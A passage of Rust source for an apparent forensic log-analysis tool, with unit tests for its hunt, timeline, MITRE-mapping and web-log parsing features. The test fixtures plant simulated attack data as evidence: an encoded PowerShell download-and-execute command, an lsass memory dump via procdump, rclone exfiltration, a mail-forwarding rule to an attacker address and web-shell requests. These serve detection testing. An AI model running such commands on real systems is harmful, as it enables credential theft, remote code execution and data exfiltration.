        heading: format!("Hunt Findings: {topic_name}"),
        lines: findings_lines,
    };

    // Build Timeline section
    let mut tl_lines = Vec::new();
    tl_lines.push(AnalystLine {
        text: format!("Chronological sequence of {total_events} matching event(s) across all files:"),
        rows: Vec::new(),
    });

    for ev in all_events.iter().take(MAX_NARRATED_TIMELINE_EVENTS) {
        let time_str = ev.utc_text.as_deref().unwrap_or("Timestamp not available");
        let mut details = Vec::new();
        if let Some(ref u) = ev.user {
            if !u.trim().is_empty() { details.push(format!("user {u}")); }
        }
        if let Some(ref h) = ev.host {
            if !h.trim().is_empty() { details.push(format!("on host {h}")); }
        }
        let actor_host = if details.is_empty() { String::new() } else { format!("{}: ", details.join(" ")) };
        let action = ev.action.as_deref().unwrap_or("event recorded");
        let tags = if ev.mitre_tags.is_empty() { String::new() } else { format!(" [{}]", ev.mitre_tags.join(" | ")) };

        tl_lines.push(AnalystLine {
            text: format!("{time_str} [{}] — {actor_host}{action}{tags}", ev.file_name),
            rows: vec![ev.row_num],
        });
    }

    if total_events > MAX_NARRATED_TIMELINE_EVENTS {
        tl_lines.push(AnalystLine {
            text: format!("… and {} more events across files.", total_events - MAX_NARRATED_TIMELINE_EVENTS),
            rows: Vec::new(),
        });
    }

    let timeline_sec = AnalystSection {
        heading: format!("Keyword Timeline: {topic_name}"),
        lines: tl_lines,
    };

    let hunt_correlated_events: Vec<CorrelatedTimelineEvent> = all_events
        .iter()
        .map(|e| CorrelatedTimelineEvent {
            file_name: e.file_name.clone(),
            path: targets
                .iter()
                .find(|t| {
                    std::path::Path::new(&t.path)
                        .file_name()
                        .map(|n| n.to_string_lossy() == e.file_name)
                        .unwrap_or(false)
                })
                .map(|t| t.path.clone())
                .unwrap_or_default(),
            row_num: e.row_num,
            epoch_ms: e.epoch_ms,
            utc_text: e.utc_text.clone(),
            user: e.user.clone(),
            host: e.host.clone(),
            action: e.action.clone(),
            details: e.details.clone(),
            mitre_tags: e.mitre_tags.clone(),
            raw_fields: e.raw_fields.clone(),
            platform: e.platform.clone(),
            log_source: e.log_source.clone(),
        })
        .collect();

    Ok(AnalystAnswer {
        intent: "hunt".to_string(),
        headline: format!("Investigative Hunt: {total_events} event(s) identified for '{topic_name}' across {} file(s).", file_match_counts.len()),
        sections: vec![findings_sec, timeline_sec],
        steps: vec![AnalystStep {
            step: "multi_file_hunt".to_string(),
            status: "ran".to_string(),
            detail: format!("scanned {} files, {total_events} matching events", file_match_counts.len()),
        }],
        report_requested: false,
        use_guided_search: false,
        scan: None,
        anomalies: None,
        activity: None,
        correlated_events: Some(hunt_correlated_events),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::ImportInfo;

    #[test]
    fn empty_timeline_ignores_persisted_intel_matches() {
        let conn = Connection::open_in_memory().unwrap();
        conn.execute_batch(
            "CREATE TABLE rows (row_num INTEGER PRIMARY KEY, evidence TEXT);
             CREATE TABLE _intel_match (row_num INTEGER NOT NULL);
             INSERT INTO _intel_match (row_num) VALUES (2), (4), (6);",
        )
        .unwrap();

        {
            let mut insert = conn
                .prepare("INSERT INTO rows (row_num, evidence) VALUES (?1, ?2)")
                .unwrap();
            for row_num in 1_i64..=600 {
                insert
                    .execute((row_num, format!("evidence row {row_num}")))
                    .unwrap();
            }
        }

        let row_ids = find_matching_timeline_rows(&conn, &[], &[]).unwrap();

        assert_eq!(row_ids.len(), 600);
        assert_eq!(row_ids.first(), Some(&1));
        assert_eq!(row_ids.last(), Some(&600));
        assert_eq!(row_ids, (1_i64..=600).collect::<Vec<_>>());
    }

    #[test]
    fn classification_covers_the_users_example_asks() {
        assert_eq!(classify_ask("what is in this xls"), AnalystIntent::Profile);
        assert_eq!(classify_ask("map this on mitre"), AnalystIntent::Map);
        assert_eq!(classify_ask("find chained activity"), AnalystIntent::Chains);
        assert_eq!(
            classify_ask("make chronological attack report"),
            AnalystIntent::Report
        );
        assert_eq!(
            classify_ask("find anything suspicious in a dfir manner"),
            AnalystIntent::Map
        );
        assert_eq!(classify_ask("what happened here?"), AnalystIntent::Profile);
        assert_eq!(
            classify_ask("parse this xls and find me row by row what activity is there"),
            AnalystIntent::Profile
        );
        assert_eq!(
            classify_ask("filter me this xls by the attacks of this user"),
            AnalystIntent::Search
        );
        assert_eq!(
            classify_ask("filter rows for alice"),
            AnalystIntent::Search
        );
        assert_eq!(
            classify_ask("mimikatz alice"),
            AnalystIntent::Hunt
        );
        assert_eq!(
            classify_ask("inbox rules"),
            AnalystIntent::Hunt
        );
        assert_eq!(
            classify_ask("inbox forwarding rules and consent grants"),
            AnalystIntent::Hunt
        );
        assert_eq!(
            classify_ask("timeline for powershell, alice"),
            AnalystIntent::Timeline
        );
        assert_eq!(
            classify_ask("chronology of mimikatz"),
            AnalystIntent::Timeline
        );
        assert_eq!(
            classify_ask("sequence of events for 192.168.1.5"),
            AnalystIntent::Timeline
        );
        assert_eq!(
            classify_ask("summarize suspicious activity and map this to MITRE ATT&CK and persistence and privilege escalation and data exfiltration and defense evasion and abnormal user agents"),
            AnalystIntent::Hunt
        );
        assert_eq!(classify_ask("find rogue users"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("find rogue devices"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("detect breaches across files"), AnalystIntent::Chains);
        assert_eq!(classify_ask("show me exfiltration in all files"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("show me communication in all files"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("find c2 communication"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("detect beaconing"), AnalystIntent::Hunt);
        assert_eq!(classify_ask("beaconing across files"), AnalystIntent::Chains);
    }

    fn fixture() -> (Connection, Vec<ColumnMeta>) {
        let conn = Connection::open_in_memory().unwrap();
        let columns = vec![
            ColumnMeta {
                sql_name: "timegenerated".into(),
                original_name: "TimeGenerated".into(),
                col_index: 0,
                inferred_type: "timestamp".into(),
            },
            ColumnMeta {
                sql_name: "account".into(),
                original_name: "Account".into(),
                col_index: 1,
                inferred_type: "text".into(),
            },
            ColumnMeta {
                sql_name: "computer".into(),
                original_name: "Computer".into(),
                col_index: 2,
                inferred_type: "text".into(),
            },
            ColumnMeta {
                sql_name: "commandline".into(),
                original_name: "CommandLine".into(),
                col_index: 3,
                inferred_type: "text".into(),
            },
        ];
        db::create_schema(&conn, &columns).unwrap();
        db::record_import_info(
            &conn,
            &ImportInfo {
                source_path: "C:\\cases\\incident.xlsx".to_string(),
                sheet_name: "Sentinel".to_string(),
                row_count: 6,
                imported_at: "2026-07-19T00:00:00Z".to_string(),
            },
        )
        .unwrap();
        let rows = [
            (1, "2026-01-05T09:00:00Z", "CORP\\eve", "WS-07", "powershell.exe -nop -w hidden -enc SQBFAFgAJwBoAHQAdABwADoALwAvADEAOQA4AC4ANQAxAC4AMQAwADAALgA3AC8AYQAnACkA"),
            (2, "2026-01-05T09:05:00Z", "CORP\\eve", "WS-07", "whoami /all"),
            (3, "2026-01-05T09:12:00Z", "CORP\\eve", "WS-07", "procdump.exe -ma lsass.exe C:\\Users\\Public\\l.dmp"),
            (4, "2026-01-05T09:30:00Z", "CORP\\eve", "WS-07", "rclone copy C:\\Users\\Public\\staging remote:exfil"),
            (5, "2026-01-05T10:00:00Z", "CORP\\dave", "WS-02", "notepad.exe C:\\notes\\todo.txt"),
            (6, "2026-01-05T10:05:00Z", "CORP\\dave", "WS-02", "ping 127.0.0.1"),
        ];
        for (row_num, ts, account, computer, cmd) in rows {
            conn.execute(
                "INSERT INTO rows (row_num, timegenerated, account, computer, commandline)
                 VALUES (?1, ?2, ?3, ?4, ?5)",
                rusqlite::params![row_num, ts, account, computer, cmd],
            )
            .unwrap();
        }
        (conn, columns)
    }

    #[test]
    fn profile_ask_runs_the_whole_pipeline_and_names_the_actor() {
        let (mut conn, columns) = fixture();
        let mut phases = Vec::new();
        let answer = ask(&mut conn, &columns, "what is in this file?", |phase| {
            phases.push(phase.to_string())
        })
        .unwrap();

        assert_eq!(answer.intent, "profile");
        assert!(!answer.report_requested);
        assert!(!answer.use_guided_search);
        assert!(phases.contains(&"mitre-scan".to_string()));

        let step_status: HashMap<&str, &str> = answer
            .steps
            .iter()
            .map(|step| (step.step.as_str(), step.status.as_str()))
            .collect();
        assert_eq!(step_status.get("data_mapping"), Some(&"ran"));
        assert_eq!(step_status.get("timeline"), Some(&"ran"));
        assert_eq!(step_status.get("mitre_scan"), Some(&"ran"));
        assert_eq!(step_status.get("anomaly_scan"), Some(&"ran"));
        assert_eq!(step_status.get("activity"), Some(&"ran"));

        let activity = answer.activity.as_ref().expect("activity summary");
        assert_eq!(activity.rows_classified, 6);
        assert!(answer
            .sections
            .iter()
            .any(|section| section.heading == "Activity, row by row"));

        let scan = answer.scan.as_ref().expect("scan summary");
        assert!(scan.match_count > 0, "curated scan should hit planted rows");
        // Suggested roles alone do not establish an examiner-confirmed host.
        for chain in &scan.chains {
            assert_eq!(chain.host.as_deref(), Some("WS-07"));
            assert!(chain.start_epoch_ms.is_some());
        }

        let anomalies = answer.anomalies.as_ref().expect("anomaly summary");
        assert!(anomalies.flagged_rows > 0);

        assert!(answer.headline.contains("WS-07"), "{}", answer.headline);
        let all_text: String = answer
            .sections
            .iter()
            .flat_map(|section| section.lines.iter())
            .map(|line| line.text.clone())
            .collect::<Vec<_>>()
            .join(" ");
        assert!(all_text.contains("CORP\\eve"), "{all_text}");
        assert!(all_text.contains("incident.xlsx"), "{all_text}");
        // Grounding: cited rows must exist in the data.
        for section in &answer.sections {
            for line in &section.lines {
                for row in &line.rows {
                    assert!((1..=6).contains(row), "cited row {row} outside dataset");
                }
            }
        }
    }

    #[test]
    fn profile_ask_reports_an_ignore_rules_step() {
        let mut conn = Connection::open_in_memory().unwrap();
        let columns = vec![db::ColumnMeta {
            sql_name: "processname".into(),
            original_name: "ProcessName".into(),
            col_index: 0,
            inferred_type: "text".into(),
        }];
        db::create_schema(&conn, &columns).unwrap();
        db::create_column_roles_table(&conn).unwrap();
        conn.execute(
            "INSERT INTO _column_roles (role, sql_name, confidence, status, reasons_json)
             VALUES ('process_name', 'processname', 1.0, 'confirmed', '[]')",
            [],
        )
        .unwrap();
        crate::db::create_ignore_rule_state_schema(&conn).unwrap();
        conn.execute(
            "INSERT INTO _custom_ignore_rules (id, name, enabled, conditions_json)
             VALUES ('qualys-agent-activity', 'Qualys Cloud Agent process activity', 1,
                     '[{\"role\":\"process_name\",\"op\":\"contains_any\",\"values\":[\"qualys\"]}]')",
            [],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO rows (row_num, processname) VALUES
             (1, 'QualysAgent.exe'), (2, 'winlogon.exe'), (3, 'explorer.exe')",
            [],
        )
        .unwrap();

        let answer = ask(&mut conn, &columns, "what is in this file?", |_| {}).unwrap();
        let ignore_step = answer
            .steps
            .iter()
            .find(|step| step.step == "ignore_rules")
            .expect("ignore_rules step must always be present");
        assert_eq!(ignore_step.status, "ran");
        assert!(
            ignore_step.detail.contains("1 row(s)")
                && ignore_step.detail.contains("Qualys Cloud Agent process activity"),
            "{}",
            ignore_step.detail
        );
        assert_eq!(answer.activity.as_ref().unwrap().rows_ignored, 1);
        assert_eq!(answer.anomalies.as_ref().unwrap().rows_ignored, 1);
    }

    #[test]
    fn report_ask_flags_report_generation() {
        let (mut conn, columns) = fixture();
        let answer = ask(&mut conn, &columns, "make me an attack report", |_| {}).unwrap();
        assert_eq!(answer.intent, "report");
        assert!(answer.report_requested);
    }

    #[test]
    fn search_ask_falls_back_without_running_the_pipeline() {
        let (mut conn, columns) = fixture();
        let answer = ask(&mut conn, &columns, "filter rows for alice", |_| {}).unwrap();
        assert_eq!(answer.intent, "search");
        assert!(answer.use_guided_search);
        assert!(answer.steps.is_empty());
        assert!(answer.scan.is_none());
    }

    #[test]
    fn keyword_timeline_generates_chronological_events() {
        let (mut conn, columns) = fixture();
        let answer = ask(&mut conn, &columns, "timeline for powershell, alice", |_| {}).unwrap();
        assert_eq!(answer.intent, "timeline");
        // Verify ONLY 1 section is returned (the timeline section) - no appended automated report!
        assert_eq!(answer.sections.len(), 1);
        assert_eq!(answer.sections[0].heading, "Keyword Timeline");
        let tl_section = &answer.sections[0];
        assert!(!tl_section.lines.is_empty());
        // First line contains all matching row IDs for filtering
        assert!(!tl_section.lines[0].rows.is_empty());
        // Headline mentions the count and keywords
        assert!(answer.headline.contains("Chronological timeline"));
    }

    #[test]
    fn quick_prompts_produce_differentiated_sections() {
        let (mut conn, columns) = fixture();

        // 1. "What is in this file?" (Profile intent) -> Dataset & Activity
        let profile_answer = ask(&mut conn, &columns, "what is in this file?", |_| {}).unwrap();
        assert_eq!(profile_answer.intent, "profile");
        let profile_headings: Vec<&str> = profile_answer.sections.iter().map(|s| s.heading.as_str()).collect();
        assert!(profile_headings.contains(&"Dataset"));
        assert!(profile_headings.contains(&"Activity, row by row"));
        assert!(!profile_headings.contains(&"Keyword Timeline"));

        // 2. "Map to MITRE" (Map intent) -> MITRE ATT&CK mapping & Attack chains
        let map_answer = ask(&mut conn, &columns, "map this to MITRE ATT&CK", |_| {}).unwrap();
        assert_eq!(map_answer.intent, "map");
        let map_headings: Vec<&str> = map_answer.sections.iter().map(|s| s.heading.as_str()).collect();
        assert!(map_headings.contains(&"MITRE ATT&CK mapping"));
        assert!(map_headings.contains(&"Attack chains"));
        assert!(!map_headings.contains(&"Dataset"));
        assert!(!map_headings.contains(&"Activity, row by row"));

        // 3. "Find chained activity" (Chains intent) -> Attack chains first
        let chains_answer = ask(&mut conn, &columns, "find chained activity", |_| {}).unwrap();
        assert_eq!(chains_answer.intent, "chains");
        let chains_headings: Vec<&str> = chains_answer.sections.iter().map(|s| s.heading.as_str()).collect();
        assert_eq!(chains_headings[0], "Attack chains");
        assert!(!chains_headings.contains(&"Dataset"));

        // 4. "Timeline" -> Timeline ONLY
        let tl_answer = ask(&mut conn, &columns, "timeline of suspicious events", |_| {}).unwrap();
        assert_eq!(tl_answer.intent, "timeline");
        assert_eq!(tl_answer.sections.len(), 1);
        assert_eq!(tl_answer.sections[0].heading, "Keyword Timeline");
    }

    #[test]
    fn m365_ual_column_heuristics_excludes_hosted_and_picks_operation() {
        let conn = Connection::open_in_memory().unwrap();
        let columns = vec![
            db::ColumnMeta {
                sql_name: "recordtype".into(),
                original_name: "RecordType".into(),
                col_index: 0,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "creationdate".into(),
                original_name: "CreationDate".into(),
                col_index: 1,
                inferred_type: "timestamp".into(),
            },
            db::ColumnMeta {
                sql_name: "userids".into(),
                original_name: "UserId".into(),
                col_index: 2,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "operation".into(),
                original_name: "Operation".into(),
                col_index: 3,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "hosted".into(),
                original_name: "Hosted".into(),
                col_index: 4,
                inferred_type: "text".into(),
            },
        ];
        db::create_schema(&conn, &columns).unwrap();
        db::create_column_roles_table(&conn).unwrap();
        db::create_row_time_table(&conn).unwrap();

        conn.execute(
            "INSERT INTO rows (row_num, recordtype, creationdate, userids, operation, hosted)
             VALUES (1, 'ExchangeItem', '2024-03-24T14:10:02Z', 'alice@corp.com', 'New-InboxRule', 'No')",
            [],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO _row_time (row_num, epoch_ms, utc_text, source_text, parse_status)
             VALUES (1, 1711289402000, '2024-03-24 14:10:02 UTC', '2024-03-24T14:10:02Z', 'parsed')",
            [],
        )
        .unwrap();

        let (section, summary) = timeline_section(&conn, &columns, &["inboxrule".into()], &[1]).unwrap();
        assert!(summary.is_some());
        assert_eq!(section.lines.len(), 2);
        let event_line = &section.lines[1].text;
        // Verify Hosted="No" is NOT displayed as a host name ("on host No")!
        assert!(!event_line.contains("on host No"), "Hosted boolean flag must not be treated as host! Line: {event_line}");
        // Verify Operation="New-InboxRule" is picked as the action!
        assert!(event_line.contains("New-InboxRule"), "Operation column should be picked as action! Line: {event_line}");
        assert!(event_line.contains("user alice@corp.com"), "UserId should be picked as user! Line: {event_line}");
    }

    #[test]
    fn hunt_ask_inbox_rules_finds_operations_and_generates_hunt_and_timeline() {
        let mut conn = Connection::open_in_memory().unwrap();
        let columns = vec![
            db::ColumnMeta {
                sql_name: "recordtype".into(),
                original_name: "RecordType".into(),
                col_index: 0,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "creationdate".into(),
                original_name: "CreationDate".into(),
                col_index: 1,
                inferred_type: "timestamp".into(),
            },
            db::ColumnMeta {
                sql_name: "userids".into(),
                original_name: "UserId".into(),
                col_index: 2,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "operation".into(),
                original_name: "Operation".into(),
                col_index: 3,
                inferred_type: "text".into(),
            },
            db::ColumnMeta {
                sql_name: "parameters".into(),
                original_name: "Parameters".into(),
                col_index: 4,
                inferred_type: "text".into(),
            },
        ];
        db::create_schema(&conn, &columns).unwrap();
        db::create_column_roles_table(&conn).unwrap();
        db::create_row_time_table(&conn).unwrap();

        conn.execute(
            "INSERT INTO rows (row_num, recordtype, creationdate, userids, operation, parameters)
             VALUES
             (1, 'ExchangeItem', '2024-03-24T14:10:02Z', 'attacker@external.com', 'New-InboxRule', 'ForwardTo=exfil@hacker.com;Name=ForwardSpam'),
             (2, 'ExchangeItem', '2024-03-24T14:15:00Z', 'attacker@external.com', 'Set-InboxRule', 'Name=ForwardSpam;DeleteMessage=true'),
             (3, 'AzureActiveDirectory', '2024-03-24T14:20:00Z', 'attacker@external.com', 'Consent to application', 'AppId=fake-app-guid')",
            [],
        )
        .unwrap();

        conn.execute(
            "INSERT INTO _row_time (row_num, epoch_ms, utc_text, source_text, parse_status)
             VALUES
             (1, 1711289402000, '2024-03-24 14:10:02 UTC', '2024-03-24T14:10:02Z', 'parsed'),
             (2, 1711289700000, '2024-03-24 14:15:00 UTC', '2024-03-24T14:15:00Z', 'parsed'),
             (3, 1711290000000, '2024-03-24 14:20:00 UTC', '2024-03-24T14:20:00Z', 'parsed')",
            [],
        )
        .unwrap();

        let answer = ask(&mut conn, &columns, "inbox rules", |_| {}).unwrap();
        assert_eq!(answer.intent, "hunt");
        assert!(!answer.use_guided_search);
        assert_eq!(answer.sections.len(), 2);
        assert_eq!(answer.sections[0].heading, "Hunt Findings: Inbox Rules & Mail Forwarding");
        assert_eq!(answer.sections[1].heading, "Keyword Timeline");

        let hunt_text: String = answer.sections[0].lines.iter().map(|l| l.text.clone()).collect::<Vec<_>>().join(" ");
        assert!(hunt_text.contains("New-InboxRule"), "Findings must highlight New-InboxRule: {hunt_text}");
        assert!(hunt_text.contains("Set-InboxRule"), "Findings must highlight Set-InboxRule: {hunt_text}");
        assert!(hunt_text.contains("attacker@external.com"), "Findings must highlight actor: {hunt_text}");
        assert!(hunt_text.contains("exfil@hacker.com"), "Findings must highlight ForwardTo recipient: {hunt_text}");
    }

    #[test]
    fn test_format_combined_host_ip_and_generic_filtering() {
        // Generic device names like "PC", "Other", "Unknown" must be suppressed
        assert_eq!(format_combined_host_ip(Some("PC"), Some("192.168.1.50")), Some("192.168.1.50".to_string()));
        assert_eq!(format_combined_host_ip(Some("Other"), Some("10.0.0.1")), Some("10.0.0.1".to_string()));
        assert_eq!(format_combined_host_ip(Some("Mac"), None), None);
        assert_eq!(format_combined_host_ip(Some("PC"), None), None);

        // Real host and IP combined
        assert_eq!(format_combined_host_ip(Some("WKSTN-01"), Some("192.168.1.50")), Some("WKSTN-01 (192.168.1.50)".to_string()));
        // GUID device id and IP combined
        assert_eq!(format_combined_host_ip(Some("a1b2c3d4-e5f6-7890-abcd-ef1234567890"), Some("68.57.203.140")), Some("68.57.203.140 [a1b2c3d4-e5f6-7890-abcd-ef1234567890]".to_string()));
        // Host equal to IP
        assert_eq!(format_combined_host_ip(Some("192.168.1.50"), Some("192.168.1.50")), Some("192.168.1.50".to_string()));
        // IP only
        assert_eq!(format_combined_host_ip(None, Some("192.168.1.50")), Some("192.168.1.50".to_string()));
    }

    #[test]
    fn test_flexible_timestamp_parsing_for_timeline() {
        // 12-hour AM/PM format
        let (epoch1, utc1) = time::parse_flexible_timestamp("9/2/2026 2:16:04 PM", true);
        assert!(epoch1.is_some(), "Must parse 12-hour PM timestamp");
        assert_eq!(utc1.as_deref(), Some("2026-09-02T14:16:04Z"));

        // Naive 24hr format defaulting to UTC
        let (epoch2, utc2) = time::parse_flexible_timestamp("2026-09-02T20:54:37", true);
        assert!(epoch2.is_some(), "Must parse naive 24hr timestamp");
        assert_eq!(utc2.as_deref(), Some("2026-09-02T20:54:37Z"));
    }

    #[test]
    fn test_synthesize_event_details_and_http_status_badges() {
        let details = synthesize_event_details(
            Some("200"),
            Some("POST"),
            Some("/wp-content/uploads/shell.php"),
            Some("cmd=whoami&action=upload"),
            Some("5420"),
            Some("curl/7.68.0"),
            None,
            None,
            None,
        ).expect("details must be synthesized");

        assert!(details.contains("[200 OK]"), "Must format 200 OK status badge: {details}");
        assert!(details.contains("method=POST"), "Must include method: {details}");
        assert!(details.contains("path=/wp-content/uploads/shell.php"), "Must include path: {details}");
        assert!(details.contains("query=cmd=whoami&action=upload"), "Must include query: {details}");
        assert!(details.contains("bytes=5420"), "Must include bytes: {details}");
        assert!(details.contains("agent=curl/7.68.0"), "Must include user agent: {details}");

        // Substatus test (e.g., IIS 403.3 Unauthorized by ACL)
        let substatus_details = synthesize_event_details(
            Some("403"),
            Some("POST"),
            Some("/upload.aspx"),
            None,
            Some("230"),
            None,
            None,
            Some("3"),
            None,
        ).expect("details must be synthesized");

        assert!(substatus_details.contains("[403.3 Forbidden]"), "Must include IIS substatus: {substatus_details}");

        // JSON detail test
        let json_detail = synthesize_event_details(
            None,
            None,
            None,
            None,
            None,
            None,
            None,
            None,
            Some(r#"{"action":"file_write","target":"/var/www/html/c99.php","success":true}"#),
        ).expect("json details must be synthesized");

        assert!(json_detail.contains("action=file_write"), "Must parse json details: {json_detail}");
        assert!(json_detail.contains("target=/var/www/html/c99.php"), "Must parse json target: {json_detail}");
        assert!(json_detail.contains("success=true"), "Must parse json boolean: {json_detail}");
    }

    #[test]
    fn test_extract_correlated_events_for_webshell_sitelog() {
        let conn = Connection::open_in_memory().unwrap();
        let cols = vec![
            ColumnMeta {
                sql_name: "cs_method".to_string(),
                original_name: "cs-method".to_string(),
                col_index: 0,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "cs_uri_stem".to_string(),
                original_name: "cs-uri-stem".to_string(),
                col_index: 1,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "cs_uri_query".to_string(),
                original_name: "cs-uri-query".to_string(),
                col_index: 2,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "sc_status".to_string(),
                original_name: "sc-status".to_string(),
                col_index: 3,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "sc_bytes".to_string(),
                original_name: "sc-bytes".to_string(),
                col_index: 4,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "c_ip".to_string(),
                original_name: "c-ip".to_string(),
                col_index: 5,
                inferred_type: "ip".to_string(),
            },
        ];

        conn.execute_batch(
            "CREATE TABLE rows (
                row_num INTEGER PRIMARY KEY,
                cs_method TEXT,
                cs_uri_stem TEXT,
                cs_uri_query TEXT,
                sc_status TEXT,
                sc_bytes TEXT,
                c_ip TEXT
            );
            INSERT INTO rows VALUES (1, 'POST', '/wp-content/uploads/shell.php', 'cmd=whoami', '200', '4096', '192.168.1.50');
            INSERT INTO rows VALUES (2, 'POST', '/wp-content/uploads/shell.php', '-', '403', '240', '192.168.1.50');
            "
        ).unwrap();

        let events = extract_correlated_events_for_rows(
            &conn,
            &cols,
            &[1, 2],
            "access_log.csv",
            "C:/logs/access_log.csv",
        );

        assert_eq!(events.len(), 2);

        // Row 1: Webshell succeeded (200 OK)
        let ev1 = &events[0];
        assert_eq!(ev1.row_num, 1);
        assert_eq!(ev1.action.as_deref(), Some("POST /wp-content/uploads/shell.php"));
        assert_eq!(ev1.host.as_deref(), Some("192.168.1.50"));
        let d1 = ev1.details.as_deref().expect("ev1 details must be present");
        assert!(d1.contains("[200 OK]"), "ev1 must have 200 OK badge: {d1}");
        assert!(d1.contains("path=/wp-content/uploads/shell.php"), "ev1 must have path: {d1}");
        assert!(d1.contains("query=cmd=whoami"), "ev1 must have query: {d1}");
        assert!(d1.contains("bytes=4096"), "ev1 must have bytes: {d1}");

        // Row 2: Webshell blocked (403 Forbidden)
        let ev2 = &events[1];
        assert_eq!(ev2.row_num, 2);
        assert_eq!(ev2.action.as_deref(), Some("POST /wp-content/uploads/shell.php"));
        let d2 = ev2.details.as_deref().expect("ev2 details must be present");
        assert!(d2.contains("[403 Forbidden]"), "ev2 must have 403 Forbidden badge: {d2}");
        assert!(!d2.contains("query=-"), "ev2 must not display empty hyphen query: {d2}");
        assert!(d2.contains("bytes=240"), "ev2 must have bytes: {d2}");
    }

    #[test]
    fn test_windowed_timeline_filters_in_sqlite_and_bounds_ipc_with_exact_count() {
        let conn = Connection::open_in_memory().unwrap();
        let cols = vec![
            ColumnMeta {
                sql_name: "ts".to_string(),
                original_name: "Timestamp".to_string(),
                col_index: 0,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "msg".to_string(),
                original_name: "Message".to_string(),
                col_index: 1,
                inferred_type: "text".to_string(),
            },
        ];
        db::create_schema(&conn, &cols).unwrap();
        db::create_row_time_table(&conn).unwrap();

        let nov25 = 1_795_564_800_000_i64; // 2026-11-25T00:00:00Z
        let nov26_start = 1_795_651_200_000_i64; // 2026-11-26T00:00:00Z
        let nov26_end = 1_795_737_599_999_i64; // 2026-11-26T23:59:59.999Z
        let nov27 = 1_795_737_600_000_i64; // 2026-11-27T00:00:00Z

        for i in 1_i64..=10 {
            let (ts_str, ep) = if i <= 2 {
                ("2026-11-25T10:00:00Z", nov25 + i * 1000)
            } else if i <= 8 {
                ("2026-11-26T12:00:00Z", nov26_start + i * 1000)
            } else {
                ("2026-11-27T01:00:00Z", nov27 + i * 1000)
            };
            conn.execute(
                "INSERT INTO rows (row_num, ts, msg) VALUES (?1, ?2, ?3)",
                rusqlite::params![i, ts_str, format!("event_{i}")],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO _row_time (row_num, epoch_ms, utc_text, source_text, parse_status) VALUES (?1, ?2, ?3, ?3, 'parsed')",
                rusqlite::params![i, ep, ts_str],
            )
            .unwrap();
        }

        // Bounded index query for 2026-11-26 with cap=3 returns 3 earliest rows + exact total=6
        let (ids, precomputed_total) = find_matching_timeline_rows_bounded(
            &conn,
            &[],
            &cols,
            Some(nov26_start),
            Some(nov26_end),
            Some(3),
        )
        .unwrap();
        assert_eq!(precomputed_total, Some(6));
        assert_eq!(ids, vec![3, 4, 5]);

        let (events, total) = extract_correlated_events_for_rows_windowed(
            &conn,
            &cols,
            &[1, 2, 3, 4, 5, 6, 7, 8, 9, 10],
            "test.csv",
            "C:/logs/test.csv",
            Some(nov26_start),
            Some(nov26_end),
            Some(3),
        );
        assert_eq!(total, 6, "exact window match count must be preserved under IPC cap");
        assert_eq!(events.len(), 3, "extracted events must obey IPC cap");
        assert_eq!(events.iter().map(|e| e.row_num).collect::<Vec<_>>(), vec![3, 4, 5]);
    }

    #[test]
    fn test_windowed_timeline_matches_any_mft_macb_timestamp_column() {
        let conn = Connection::open_in_memory().unwrap();
        let cols = vec![
            ColumnMeta {
                sql_name: "created0x10".to_string(),
                original_name: "Created0x10".to_string(),
                col_index: 0,
                inferred_type: "timestamp".to_string(),
            },
            ColumnMeta {
                sql_name: "lastmodified0x10".to_string(),
                original_name: "LastModified0x10".to_string(),
                col_index: 1,
                inferred_type: "timestamp".to_string(),
            },
            ColumnMeta {
                sql_name: "lastaccess0x10".to_string(),
                original_name: "LastAccess0x10".to_string(),
                col_index: 2,
                inferred_type: "timestamp".to_string(),
            },
            ColumnMeta {
                sql_name: "lastrecordchange0x10".to_string(),
                original_name: "LastRecordChange0x10".to_string(),
                col_index: 3,
                inferred_type: "text".to_string(),
            },
            ColumnMeta {
                sql_name: "filename".to_string(),
                original_name: "FileName".to_string(),
                col_index: 4,
                inferred_type: "text".to_string(),
            },
        ];
        db::create_schema(&conn, &cols).unwrap();
        db::create_row_time_table(&conn).unwrap();

        let nov26_start = 1_795_651_200_000_i64; // 2026-11-26T00:00:00Z
        let nov26_end = 1_795_737_599_999_i64; // 2026-11-26T23:59:59.999Z
        let old_epoch = 1_577_836_800_000_i64; // 2020-01-01T00:00:00Z

        // Row 1: Created in 2020, Modified on 2026-11-26 -> MUST match 2026-11-26!
        conn.execute(
            "INSERT INTO rows (row_num, created0x10, lastmodified0x10, lastaccess0x10, lastrecordchange0x10, filename)
             VALUES (1, '2020-01-01 00:00:00', '2026-11-26 14:22:00', '2026-11-27 01:00:00', '2020-01-01 00:00:00', 'payload.exe')",
            [],
        )
        .unwrap();
        // Row 2: Created in 2020, Accessed on 2026-11-26 -> MUST match 2026-11-26!
        conn.execute(
            "INSERT INTO rows (row_num, created0x10, lastmodified0x10, lastaccess0x10, lastrecordchange0x10, filename)
             VALUES (2, '2020-01-01 00:00:00', '2020-01-02 00:00:00', '2026-11-26 23:10:00', '2020-01-01 00:00:00', 'notes.txt')",
            [],
        )
        .unwrap();
        // Row 3: All timestamps outside 2026-11-26 -> MUST NOT match
        conn.execute(
            "INSERT INTO rows (row_num, created0x10, lastmodified0x10, lastaccess0x10, lastrecordchange0x10, filename)
             VALUES (3, '2020-01-01 00:00:00', '2020-01-02 00:00:00', '2026-11-27 00:00:05', '2020-01-01 00:00:00', 'benign.dll')",
            [],
        )
        .unwrap();
